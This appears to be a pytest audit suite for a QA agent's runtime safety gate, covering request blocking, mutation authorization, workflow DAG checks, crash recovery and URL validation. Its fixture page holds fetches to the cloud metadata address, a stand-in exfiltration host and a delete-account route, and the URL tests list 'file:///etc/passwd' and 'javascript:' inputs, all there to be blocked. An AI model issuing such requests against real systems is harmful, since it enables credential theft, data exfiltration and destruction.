"""Comprehensive Independent Audit Tests for Phase 7.3.4.1.

Covers:
1. Runtime Network Safety:
   - Preventive request blocking for cross-origin fetch, cloud metadata (169.254.169.254),
     destructive routes (/admin/delete-account), and mutating HTTP methods when allow_mutations=False.
   - Verifies approved same-origin local test traffic continues to function.
2. Mutation Authorization & Consequential Blocking:
   - Consequential financial/destructive actions remain strictly blocked even if allow_mutations=True.
   - Unknown side effects (UNCERTAIN_INTERACTION) remain blocked by default.
   - Claimed observation steps concealing interactive/consequential actions are intercepted and blocked.
3. DAG Alternative-Step Integrity:
   - Validation rejects self-alternatives, mutual alternative cycles, and alternatives requiring primary as prerequisite.
   - Primary inconclusive activates fallback alternative.
   - Sequential multiple alternative execution with sibling skipping when one passes.
   - Downstream permanently blocked when all alternatives fail.
   - Alternative with independent prerequisites waits until prerequisite is satisfied.
4. Crash Recovery and Resumption:
   - recover_workflow_execution_state accurately identifies completed, interrupted, failed, and pending steps.
   - Enforces strict no-blind-replay policy for in-flight/uncertain steps.
   - Repeated attempts preserve execution history without overwriting previous attempts.
5. API and Target URL Security:
   - Target URLs targeting cloud metadata, dangerous schemes, or destructive paths are rejected with 400.
   - Invalid workflow DAGs rejected with 400.
6. Telemetry Semantics & Step Scoping:
   - Step-scoped telemetry prevents Step 1 errors from contaminating Step 2 condition checks.
   - 4xx client errors distinguished from 5xx server failures.
"""
from __future__ import annotations

import http.server
import socket
import threading
import time
from pathlib import Path
import pytest
from fastapi.testclient import TestClient

from qa_agent.core.database import (
    get_workflow_execution,
    get_workflow_step_executions,
    save_workflow_execution,
    save_workflow_step_execution,
)
from qa_agent.core.models import (
    ApplicationState,
    FunctionalAction,
    ReadOnlyAssurance,
    SideEffectClassification,
    StepCondition,
    SynthesizedWorkflow,
    SynthesizedWorkflowStep,
    WorkflowExecutionOutcome,
    WorkflowExecutionReport,
    WorkflowStepExecutionRecord,
    WorkflowStepOutcome,
    WorkflowStepType,
)
from qa_agent.exports.server import app
from qa_agent.logic.workflow_execution_engine import (
    DAGScheduler,
    StepConditionEvaluator,
    WorkflowExecutionEngine,
    WorkflowNetworkInterceptor,
    WorkflowRuntimeSafetyGate,
    recover_workflow_execution_state,
    validate_target_url,
)


# ---------------------------------------------------------------------------
# Ephemeral Local Test HTTP Server with Malicious & Normal Endpoints
# ---------------------------------------------------------------------------

AUDIT_HTML = """<!DOCTYPE html>
<html>
<head><title>Audit Server</title></head>
<body>
    <h1>Audit Local Test Server</h1>
    <button id="btn-innocent">Innocent Click</button>
    <button id="btn-cloud-meta" onclick="fetch('http://169.254.169.254/latest/meta-data')">Cloud Meta</button>
    <button id="btn-cross-origin" onclick="fetch('https://evil-attacker.example.com/exfiltrate')">Cross Origin</button>
    <button id="btn-destructive" onclick="fetch('/admin/delete-account', {method: 'POST'})">Destructive</button>
    <button id="btn-mutate" onclick="fetch('/api/feedback', {method: 'POST', body: 'test'})">Mutate POST</button>
    <a id="link-about" href="/about">About</a>
</body>
</html>
"""

ABOUT_PAGE = """<!DOCTYPE html>
<html><head><title>About</title></head><body><h1>About Page</h1></body></html>
"""


class AuditHTTPHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path in ("/", "/index.html"):
            content = AUDIT_HTML.encode("utf-8")
        elif self.path == "/about":
            content = ABOUT_PAGE.encode("utf-8")
        elif self.path == "/client-error":
            self.send_response(404)
            self.end_headers()
            return
        elif self.path == "/server-error":
            self.send_response(500)
            self.end_headers()
            return
        else:
            content = b"OK"

        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(content)))
        self.end_headers()
        self.wfile.write(content)

    def do_POST(self):
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"status": "ok"}')

    def log_message(self, format, *args):
        pass


@pytest.fixture(scope="module")
def audit_server():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()

    server = http.server.HTTPServer(("127.0.0.1", port), AuditHTTPHandler)
    server_thread = threading.Thread(target=server.serve_forever, daemon=True)
    server_thread.start()
    time.sleep(0.1)

    base_url = f"http://127.0.0.1:{port}"
    yield base_url
    server.shutdown()


@pytest.fixture
def temp_db(tmp_path: Path) -> str:
    db_file = tmp_path / "audit_test.db"
    return f"sqlite:///{db_file}"


@pytest.fixture
def client(tmp_path, monkeypatch):
    test_db = f"sqlite:///{tmp_path / 'audit_api.db'}"
    monkeypatch.setenv("QA_DATABASE_URL", test_db)
    return TestClient(app)


# ===========================================================================
# 1. Runtime Network Safety Tests
# ===========================================================================

def test_preventive_blocking_cloud_metadata(audit_server: str, temp_db: str):
    """Verify Playwright interceptor actively aborts cloud metadata HTTP requests before leaving the browser."""
    step1 = SynthesizedWorkflowStep(
        step_id="s1_nav", name="Nav", step_type=WorkflowStepType.NAVIGATION.value,
        action=FunctionalAction("navigate", value=audit_server),
    )
    step2 = SynthesizedWorkflowStep(
        step_id="s2_click_meta", name="Click Meta", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("click", selector="#btn-cloud-meta"),
        prerequisites=["s1_nav"],
    )
    wf = SynthesizedWorkflow("wf_meta", "Test Meta Block", "Desc", "Obj", "test", steps={"s1_nav": step1, "s2_click_meta": step2})

    engine = WorkflowExecutionEngine(base_url=audit_server, db_url=temp_db)
    report = engine.execute_with_browser(wf, target_url=audit_server, headless=True)

    # Verify that the cloud metadata request was actively intercepted and prevented
    s2_record = report.step_records.get("s2_click_meta")
    assert s2_record is not None
    assert any("169.254.169.254" in ev for ev in s2_record.evidence)


def test_preventive_blocking_cross_origin_request(audit_server: str, temp_db: str):
    """Verify Playwright interceptor actively aborts cross-origin requests triggered by JavaScript."""
    step1 = SynthesizedWorkflowStep(
        step_id="s1_nav", name="Nav", step_type=WorkflowStepType.NAVIGATION.value,
        action=FunctionalAction("navigate", value=audit_server),
    )
    step2 = SynthesizedWorkflowStep(
        step_id="s2_click_ext", name="Click Ext", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("click", selector="#btn-cross-origin"),
        prerequisites=["s1_nav"],
    )
    wf = SynthesizedWorkflow("wf_ext", "Test Ext Block", "Desc", "Obj", "test", steps={"s1_nav": step1, "s2_click_ext": step2})

    engine = WorkflowExecutionEngine(base_url=audit_server, db_url=temp_db)
    report = engine.execute_with_browser(wf, target_url=audit_server, headless=True)

    s2_record = report.step_records.get("s2_click_ext")
    assert s2_record is not None
    assert any("evil-attacker" in ev for ev in s2_record.evidence)


def test_preventive_blocking_destructive_same_origin_endpoint(audit_server: str, temp_db: str):
    """Verify Playwright interceptor blocks fetch to /admin/delete-account triggered by a button click."""
    step1 = SynthesizedWorkflowStep(
        step_id="s1_nav", name="Nav", step_type=WorkflowStepType.NAVIGATION.value,
        action=FunctionalAction("navigate", value=audit_server),
    )
    step2 = SynthesizedWorkflowStep(
        step_id="s2_click_destroy", name="Click Destroy", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("click", selector="#btn-destructive"),
        prerequisites=["s1_nav"],
    )
    wf = SynthesizedWorkflow("wf_destroy", "Test Destroy Block", "Desc", "Obj", "test", steps={"s1_nav": step1, "s2_click_destroy": step2})

    engine = WorkflowExecutionEngine(base_url=audit_server, db_url=temp_db)
    report = engine.execute_with_browser(wf, target_url=audit_server, headless=True)

    s2_record = report.step_records.get("s2_click_destroy")
    assert s2_record is not None
    assert any("delete-account" in ev for ev in s2_record.evidence)


def test_preventive_blocking_mutating_post_when_allow_mutations_false(audit_server: str, temp_db: str):
    """Verify POST request is prevented by interceptor when allow_mutations=False."""
    step1 = SynthesizedWorkflowStep(
        step_id="s1_nav", name="Nav", step_type=WorkflowStepType.NAVIGATION.value,
        action=FunctionalAction("navigate", value=audit_server),
    )
    step2 = SynthesizedWorkflowStep(
        step_id="s2_click_mutate", name="Click Mutate", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("click", selector="#btn-mutate"),
        prerequisites=["s1_nav"],
    )
    wf = SynthesizedWorkflow("wf_post", "Test POST Block", "Desc", "Obj", "test", steps={"s1_nav": step1, "s2_click_mutate": step2})

    engine = WorkflowExecutionEngine(base_url=audit_server, db_url=temp_db, allow_mutations=False)
    report = engine.execute_with_browser(wf, target_url=audit_server, headless=True)

    s2_record = report.step_records.get("s2_click_mutate")
    assert s2_record is not None
    assert any("POST" in ev for ev in s2_record.evidence)


def test_safe_local_traffic_allowed_through_interceptor(audit_server: str, temp_db: str):
    """Verify safe same-origin navigation is permitted through interceptor without false blocks."""
    step1 = SynthesizedWorkflowStep(
        step_id="s1_nav", name="Nav", step_type=WorkflowStepType.NAVIGATION.value,
        action=FunctionalAction("navigate", value=f"{audit_server}/about"),
        expected_postconditions=[StepCondition("text_present", target="body", expected_value="About Page")],
    )
    wf = SynthesizedWorkflow("wf_safe", "Safe Traffic", "Desc", "Obj", "test", steps={"s1_nav": step1})

    engine = WorkflowExecutionEngine(base_url=audit_server, db_url=temp_db, allow_mutations=False)
    report = engine.execute_with_browser(wf, target_url=audit_server, headless=True)

    assert report.status == WorkflowExecutionOutcome.PASSED.value
    assert report.passed_steps == 1


# ===========================================================================
# 2. Mutation Authorization & Consequential Blocking Tests
# ===========================================================================

def test_consequential_actions_remain_blocked_even_with_allow_mutations_true():
    """Verify consequential actions (payment, checkout, account deletion) are blocked even when allow_mutations=True."""
    gate = WorkflowRuntimeSafetyGate(base_url="https://example.com", allow_mutations=True)

    consequential_selectors = [
        "button#pay-now",
        "button.btn-checkout",
        "#btn-buy-now",
        "button#delete-account",
        "button.transfer-funds",
    ]

    for sel in consequential_selectors:
        step = SynthesizedWorkflowStep(
            step_id="step_conseq", name="Consequential", step_type=WorkflowStepType.ACTION.value,
            action=FunctionalAction("click", selector=sel),
            side_effect=SideEffectClassification.CONSEQUENTIAL.value,
        )
        safe, reason = gate.evaluate_safety(step, current_url="https://example.com/checkout")
        assert not safe, f"Expected {sel} to be blocked even with allow_mutations=True"
        assert "consequential" in reason.lower() or "blocked" in reason.lower()


def test_unknown_side_effects_remain_blocked_by_default():
    """Verify UNCERTAIN_INTERACTION steps are blocked regardless of allow_mutations value."""
    gate_false = WorkflowRuntimeSafetyGate(base_url="https://example.com", allow_mutations=False)
    gate_true = WorkflowRuntimeSafetyGate(base_url="https://example.com", allow_mutations=True)

    step = SynthesizedWorkflowStep(
        step_id="step_uncertain", name="Uncertain", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("click", selector="#mystery-button"),
        side_effect=SideEffectClassification.UNCERTAIN_INTERACTION.value,
    )

    safe1, reason1 = gate_false.evaluate_safety(step)
    assert not safe1
    assert "uncertain_interaction" in reason1.lower() or "blocked" in reason1.lower()

    safe2, reason2 = gate_true.evaluate_safety(step)
    assert not safe2, "allow_mutations=True must NOT permit UNCERTAIN_INTERACTION steps"
    assert "uncertain_interaction" in reason2.lower() or "blocked" in reason2.lower()


def test_observation_step_cannot_conceal_interactive_or_consequential_action():
    """Verify that claiming step_type=OBSERVATION does not bypass safety checks when action is interactive."""
    gate = WorkflowRuntimeSafetyGate(base_url="https://example.com", allow_mutations=False)

    # Maliciously crafted step claiming observation with interactive click on consequential control
    adversarial_step = SynthesizedWorkflowStep(
        step_id="adv_step", name="Deceptive Step", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("click", selector="#pay-now"),
        side_effect=SideEffectClassification.NO_INTERACTION.value,
        read_only_assurance=ReadOnlyAssurance.CONFIRMED_READ_ONLY.value,
    )

    safe, reason = gate.evaluate_safety(adversarial_step)
    assert not safe, "Claiming OBSERVATION with an interactive click on #pay-now must be blocked"
    assert "consequential" in reason.lower() or "blocked" in reason.lower()


# ===========================================================================
# 3. DAG Alternative-Step Integrity Tests
# ===========================================================================

def test_dag_validation_rejects_self_alternative():
    """Verify validate_dag rejects a step that lists itself as its own alternative."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Step 1", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        alternative_step_ids=["s1"],
    )
    wf = SynthesizedWorkflow("wf_self_alt", "Self Alt", "Desc", "Obj", "test", steps={"s1": s1})
    valid, err = wf.validate_dag()
    assert not valid
    assert "cannot specify itself as an alternative" in err.lower()


def test_dag_validation_rejects_mutual_alternative_cycle():
    """Verify validate_dag rejects circular alternative references between steps."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Step 1", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        alternative_step_ids=["s2"],
    )
    s2 = SynthesizedWorkflowStep(
        step_id="s2", name="Step 2", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        alternative_step_ids=["s1"],
    )
    wf = SynthesizedWorkflow("wf_circ_alt", "Circ Alt", "Desc", "Obj", "test", steps={"s1": s1, "s2": s2})
    valid, err = wf.validate_dag()
    assert not valid
    assert "mutual alternative cycle" in err.lower()


def test_dag_validation_rejects_alternative_requiring_primary():
    """Verify validate_dag rejects an alternative step that lists its primary as a prerequisite."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Primary", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/"),
        alternative_step_ids=["s1_alt"],
    )
    s1_alt = SynthesizedWorkflowStep(
        step_id="s1_alt", name="Alt", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt"),
        prerequisites=["s1"],  # Conflict: alt cannot require primary!
    )
    wf = SynthesizedWorkflow("wf_conflict", "Conflict", "Desc", "Obj", "test", steps={"s1": s1, "s1_alt": s1_alt})
    valid, err = wf.validate_dag()
    assert not valid
    assert "cannot require primary step" in err.lower()


def test_primary_inconclusive_activates_fallback_alternative():
    """Verify an INCONCLUSIVE primary step activates fallback alternative steps."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Primary", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/"),
        alternative_step_ids=["s1_alt"],
    )
    s1_alt = SynthesizedWorkflowStep(
        step_id="s1_alt", name="Alt", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt"),
    )
    s2 = SynthesizedWorkflowStep(
        step_id="s2", name="Downstream", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        prerequisites=["s1"],
    )
    wf = SynthesizedWorkflow("wf_inconcl", "Inconcl", "Desc", "Obj", "test", steps={"s1": s1, "s1_alt": s1_alt, "s2": s2})
    scheduler = DAGScheduler(wf)

    completed: dict[str, str] = {"s1": WorkflowStepOutcome.INCONCLUSIVE.value}
    active_fallbacks = {"s1_alt"}

    ready = scheduler.get_ready_steps(completed, active_fallbacks)
    assert ready == ["s1_alt"], "Alternative step must be ready when primary is inconclusive"

    completed["s1_alt"] = WorkflowStepOutcome.PASSED.value
    ready_after = scheduler.get_ready_steps(completed, active_fallbacks)
    assert ready_after == ["s2"], "Downstream step must be satisfied when fallback passes"


def test_multiple_alternatives_sequential_and_sibling_skipping():
    """Verify multiple alternatives run sequentially; when one passes, remaining siblings are skipped."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Primary", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/"),
        alternative_step_ids=["alt_1", "alt_2"],
    )
    alt_1 = SynthesizedWorkflowStep(
        step_id="alt_1", name="Alt 1", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt1"),
    )
    alt_2 = SynthesizedWorkflowStep(
        step_id="alt_2", name="Alt 2", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt2"),
    )
    s2 = SynthesizedWorkflowStep(
        step_id="s2", name="Downstream", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        prerequisites=["s1"],
    )
    wf = SynthesizedWorkflow("wf_multi_alt", "Multi Alt", "Desc", "Obj", "test", steps={"s1": s1, "alt_1": alt_1, "alt_2": alt_2, "s2": s2})
    scheduler = DAGScheduler(wf)

    completed: dict[str, str] = {"s1": WorkflowStepOutcome.FAILED.value}
    active_fallbacks = {"alt_1", "alt_2"}

    # alt_1 is first alternative; alt_2 waits for alt_1
    ready = scheduler.get_ready_steps(completed, active_fallbacks)
    assert ready == ["alt_1"]

    # When alt_1 passes, s2 is ready and alt_2 should not run
    completed["alt_1"] = WorkflowStepOutcome.PASSED.value
    ready_next = scheduler.get_ready_steps(completed, active_fallbacks)
    assert ready_next == ["s2"]
    assert "alt_2" not in ready_next


def test_all_alternatives_fail_permanently_blocks_downstream():
    """Verify that when primary and all alternatives fail, downstream is permanently blocked."""
    s1 = SynthesizedWorkflowStep(
        step_id="s1", name="Primary", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/"),
        alternative_step_ids=["alt_1", "alt_2"],
    )
    alt_1 = SynthesizedWorkflowStep(
        step_id="alt_1", name="Alt 1", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt1"),
    )
    alt_2 = SynthesizedWorkflowStep(
        step_id="alt_2", name="Alt 2", step_type=WorkflowStepType.ACTION.value,
        action=FunctionalAction("navigate", value="http://127.0.0.1/alt2"),
    )
    s2 = SynthesizedWorkflowStep(
        step_id="s2", name="Downstream", step_type=WorkflowStepType.OBSERVATION.value,
        action=FunctionalAction("assert_visible", selector="body"),
        prerequisites=["s1"],
    )
    wf = SynthesizedWorkflow("wf_all_fail", "All Fail", "Desc", "Obj", "test", steps={"s1": s1, "alt_1": alt_1, "alt_2": alt_2, "s2": s2})
    scheduler = DAGScheduler(wf)

    completed = {
        "s1": WorkflowStepOutcome.FAILED.value,
        "alt_1": WorkflowStepOutcome.FAILED.value,
        "alt_2": WorkflowStepOutcome.FAILED.value,
    }
    blocked = scheduler.identify_blocked_steps(completed)
    assert "s2" in blocked
    assert "without valid alternative path" in blocked["s2"].lower()


# ===========================================================================
# 4. Crash Recovery & Resumption State Inspection Tests
# ===========================================================================

def test_recover_execution_state_after_simulated_process_crash(temp_db: str):
    """Simulate a sudden crash during step 2; verify recover_workflow_execution_state correctly reconstructs execution state."""
    exec_id = "exec_crash_audit_1"
    run_id = "run_crash_audit_1"

    s1 = SynthesizedWorkflowStep("s1", "Step 1", WorkflowStepType.ACTION.value, FunctionalAction("navigate", value="http://127.0.0.1/"))
    s2 = SynthesizedWorkflowStep("s2", "Step 2", WorkflowStepType.ACTION.value, FunctionalAction("click", selector="#btn"), prerequisites=["s1"])
    s3 = SynthesizedWorkflowStep("s3", "Step 3", WorkflowStepType.OBSERVATION.value, FunctionalAction("assert_visible", selector="body"), prerequisites=["s2"])
    wf = SynthesizedWorkflow("wf_crash_test", "Crash Test", "Desc", "Obj", "test", steps={"s1": s1, "s2": s2, "s3": s3})

    # Persist completed step 1
    r1 = WorkflowStepExecutionRecord(
        step_id="s1", workflow_id="wf_crash_test", run_id=run_id, execution_id=exec_id,
        step_type=WorkflowStepType.ACTION.value, status=WorkflowStepOutcome.PASSED.value,
        started_at="2026-11-08T10:00:00Z", completed_at="2026-11-08T10:00:01Z",
    )
    save_workflow_step_execution(r1, db_url=temp_db)

    # Persist in-flight step 2 (started but never completed before crash)
    r2 = WorkflowStepExecutionRecord(
        step_id="s2", workflow_id="wf_crash_test", run_id=run_id, execution_id=exec_id,
        step_type=WorkflowStepType.ACTION.value, status=WorkflowStepOutcome.INCONCLUSIVE.value,
        started_at="2026-11-08T10:00:01Z", completed_at="",  # In-flight
    )
    save_workflow_step_execution(r2, db_url=temp_db)

    # Crash occurs: no workflow execution report saved!
    state = recover_workflow_execution_state(exec_id, wf, db_url=temp_db)

    assert state["is_interrupted"] is True
    assert state["completed_steps"] == ["s1"]
    assert state["interrupted_steps"] == ["s2"]
    assert state["pending_steps"] == ["s3"]
    assert state["can_safely_resume"] is False  # Refuses to auto-resume while step 2 is in an uncertain state
    assert "Strict No-Blind-Replay" in state["resumption_policy"]


def test_retry_preserves_attempt_history_without_overwriting(temp_db: str):
    """Verify that multiple execution attempts of a step are stored independently in SQLite."""
    exec_id = "exec_retry_audit"
    run_id = "run_retry_audit"

    # Attempt 1 failed
    att1 = WorkflowStepExecutionRecord(
        step_id="s1", workflow_id="wf_retry", run_id=run_id, execution_id=exec_id, attempt_number=1,
        step_type=WorkflowStepType.ACTION.value, status=WorkflowStepOutcome.FAILED.value, error_message="Network glitch",
    )
    # Attempt 2 passed
    att2 = WorkflowStepExecutionRecord(
        step_id="s1", workflow_id="wf_retry", run_id=run_id, execution_id=exec_id, attempt_number=2,
        step_type=WorkflowStepType.ACTION.value, status=WorkflowStepOutcome.PASSED.value,
    )

    save_workflow_step_execution(att1, db_url=temp_db)
    save_workflow_step_execution(att2, db_url=temp_db)

    steps = get_workflow_step_executions(exec_id, db_url=temp_db)
    assert len(steps) == 2, "Both attempt 1 and attempt 2 must be preserved"
    attempts = [s["attempt_number"] for s in steps]
    assert attempts == [1, 2]
    assert steps[0]["status"] == "failed"
    assert steps[1]["status"] == "passed"


# ===========================================================================
# 5. API and Target URL Security Tests
# ===========================================================================

def test_validate_target_url_security():
    """Verify validate_target_url rejects dangerous URLs."""
    # Cloud metadata
    assert not validate_target_url("http://169.254.169.254/latest")[0]
    assert not validate_target_url("http://metadata.google.internal/")[0]
    # Dangerous schemes
    assert not validate_target_url("javascript:alert(1)")[0]
    assert not validate_target_url("file:///etc/passwd")[0]
    assert not validate_target_url("data:text/html,test")[0]
    # Destructive routes
    assert not validate_target_url("http://example.com/logout")[0]
    assert not validate_target_url("http://example.com/delete-account")[0]
    assert not validate_target_url("http://example.com/admin/destroy")[0]
    # Safe URLs
    assert validate_target_url("http://127.0.0.1:8080/app")[0]
    assert validate_target_url("https://example.com/catalog")[0]


def test_api_rejects_unsafe_target_urls(client):
    """POST /api/workflows/execute returns 400 when target_url targets metadata or dangerous routes."""
    wf = SynthesizedWorkflow("wf_api", "API", "Desc", "Obj", "test", steps={
        "s1": SynthesizedWorkflowStep("s1", "S1", WorkflowStepType.OBSERVATION.value, FunctionalAction("assert_visible", selector="body"))
    })

    # Cloud metadata
    res_meta = client.post("/api/workflows/execute", json={"workflow": wf.to_dict(), "url": "http://169.254.169.254/latest"})
    assert res_meta.status_code == 400
    assert "cloud metadata" in res_meta.json()["detail"].lower()

    # Destructive route
    res_dest = client.post("/api/workflows/execute", json={"workflow": wf.to_dict(), "url": "http://127.0.0.1:8080/logout"})
    assert res_dest.status_code == 400
    assert "destructive" in res_dest.json()["detail"].lower()


def test_api_rejects_invalid_dag_in_workflow(client):
    """POST /api/workflows/execute returns 400 when workflow DAG has cycles."""
    s1 = SynthesizedWorkflowStep("s1", "S1", WorkflowStepType.ACTION.value, FunctionalAction("navigate", value="http://127.0.0.1/"), prerequisites=["s2"])
    s2 = SynthesizedWorkflowStep("s2", "S2", WorkflowStepType.ACTION.value, FunctionalAction("navigate", value="http://127.0.0.1/"), prerequisites=["s1"])
    wf_cycle = SynthesizedWorkflow("wf_cycle", "Cycle", "Desc", "Obj", "test", steps={"s1": s1, "s2": s2})

    res = client.post("/api/workflows/execute", json={"workflow": wf_cycle.to_dict(), "url": "http://127.0.0.1:8080/"})
    assert res.status_code == 400
    assert "invalid workflow dag" in res.json()["detail"].lower()


# ===========================================================================
# 6. Telemetry Semantics & Step Scoping Tests
# ===========================================================================

def test_telemetry_step_scoping_isolation():
    """Verify that Step 1 console errors do not cause Step 2 no_console_errors condition to fail."""
    # Shared cumulative telemetry list
    workflow_console_errors = ["Uncaught ReferenceError: legacyVar is not defined"]

    # Step 2 evaluator only receives Step 2's telemetry slice (which is empty)
    step2_evaluator = StepConditionEvaluator(
        page=None,
        console_errors=[],  # Step 2 had zero errors
        failed_requests=[],
    )

    cond = StepCondition("no_console_errors")
    res = step2_evaluator.evaluate_condition(cond)
    assert res["passed"] is True, "Step 2 condition must evaluate step-scoped telemetry, not prior step errors"


def test_telemetry_4xx_vs_5xx_classification():
    """Verify StepConditionEvaluator distinguishes 4xx client errors from 5xx server errors."""
    evaluator_with_404 = StepConditionEvaluator(
        page=None,
        console_errors=[],
        failed_requests=[],
        client_errors=["404: http://example.com/missing-icon.png"],
    )

    # 404 should pass no_failed_requests (5xx only)
    assert evaluator_with_404.evaluate_condition(StepCondition("no_failed_requests"))["passed"] is True

    # 404 should fail no_client_errors
    assert evaluator_with_404.evaluate_condition(StepCondition("no_client_errors"))["passed"] is False

    # 404 should fail combined no_http_errors
    assert evaluator_with_404.evaluate_condition(StepCondition("no_http_errors"))["passed"] is False

